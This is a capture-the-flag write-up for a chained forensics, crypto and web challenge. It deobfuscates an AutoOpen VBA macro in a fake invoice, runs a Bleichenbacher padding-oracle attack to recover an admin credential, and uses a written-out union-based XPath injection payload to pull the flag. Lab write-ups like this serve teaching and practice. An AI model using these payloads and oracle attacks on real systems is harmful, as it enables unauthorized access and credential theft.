# Hived Off (CRW1) — CTF7

## Category
Forensics → Crypto → Web (three-stage chained challenge)

## Summary
A quarantined "quarterly invoice" OLE2 document carries an `AutoOpen` VBA macro
that deobfuscates to an oracle token and a beacon endpoint. That endpoint is a
PKCS#1 v1.5 "credential unwrap" service with a Bleichenbacher padding oracle;
the recovered admin credential logs into a directory admin portal whose search
splices input straight into an XPath query. A union-based XPath injection pulls
the flag node.

## Steps

### Stage 1 — Forensics: VBA macro deobfuscation
`http://2.31.70.16:16240/quarterly_invoice.doc` is an OLE2 compound file.
`olevba` (oletools) extracts `Module1`:

```vba
Private Const XKEY As Long = &H5A
Private Function Deob(ByVal s As String) As String
    t = StrReverse(s)
    raw = DecodeBase64(t)
    For i = 0 To UBound(raw): raw(i) = raw(i) Xor XKEY: Next i
    Deob = BytesToStr(raw)
End Function
Sub AutoOpen(): cfg = Deob("<blob>"): Call Stage(cfg)
```

Deobfuscate: reverse the blob, base64-decode, XOR each byte with `0x5A`:

```
oracle_token=otk_305f1191177699ef426be16ecc2c8942;endpoint=tcp://hived-off-oracle:16241
```

`stage1_deobfuscate.py` reproduces this.

### Stage 2 — Crypto: Bleichenbacher padding oracle
Connect to `2.31.70.16:16241`, `AUTH otk_...` to receive
`n, e=65537, k=128` and `target_ciphertext`. The service answers
`DECRYPT <hex>` with `VALID`/`INVALID`; testing showed `VALID` iff the RSA
plaintext starts with `00 02` (i.e. lies in `[2B, 3B)`), a classic
PKCS#1 v1.5 prefix oracle.

`attack.py` implements Bleichenbacher's adaptive chosen-ciphertext attack
(step 2.a/2.b/2.c + interval narrowing) with a pool of persistent connections.
It recovered the target block:

```
0002b4d6...2dee80 00 61646d5f366136326132663439666139343861346630316162653930
```

Strip the padding → credential:

```
adm_6a62a2f49fa948a4f01abe90
```

Notes on the run: the oracle only checks the two-byte prefix, so the plaintext
block is recovered with ~34,800 queries (~8 min). Connection concurrency was
capped at ~5 (extra connections starve), so `attack.py` was run with `5`.

### Stage 3 — Web: XPath injection
`http://2.31.70.16:16242/` is a "Directory Admin" console. Login is
`admin` / `adm_6a62a2f49fa948a4f01abe90` (returns `{"message":"welcome, admin"}`).

The search endpoint builds this XPath:

```
/directory/users/user[contains(displayName, '<q>')]/displayName
```

An empty query lists all display names; the input is free-form inside the
string literal. Closing the predicate and unioning in a `//flag` path:

```python
q = "')] | //flag | //flag[contains(displayName,'"
```

produces

```
/directory/users/user[contains(displayName, '')] | //flag | //flag[contains(displayName,'')]/displayName
```

and the response's `results` include the flag node value:

```
ctf7{vba_macro_bleichenbacher_xpath_pivot}
```

`stage3_xpath.py` reproduces login + injection.

## Reproduce
```bash
cd "CTF7/HivedOff"
python3 stage1_deobfuscate.py quarterly_invoice.doc      # token + endpoint
python3 attack.py 5 16384                                 # Bleichenbacher -> cred.txt
python3 stage3_xpath.py admin adm_6a62a2f49fa948a4f01abe90
```

Fetched attachment and stage-1 output:
- oracle_token: `otk_305f1191177699ef426be16ecc2c8942`
- endpoint: `hived-off-oracle:16241` (reachable at `2.31.70.16:16241`)

## Flag
```
ctf7{vba_macro_bleichenbacher_xpath_pivot}
```
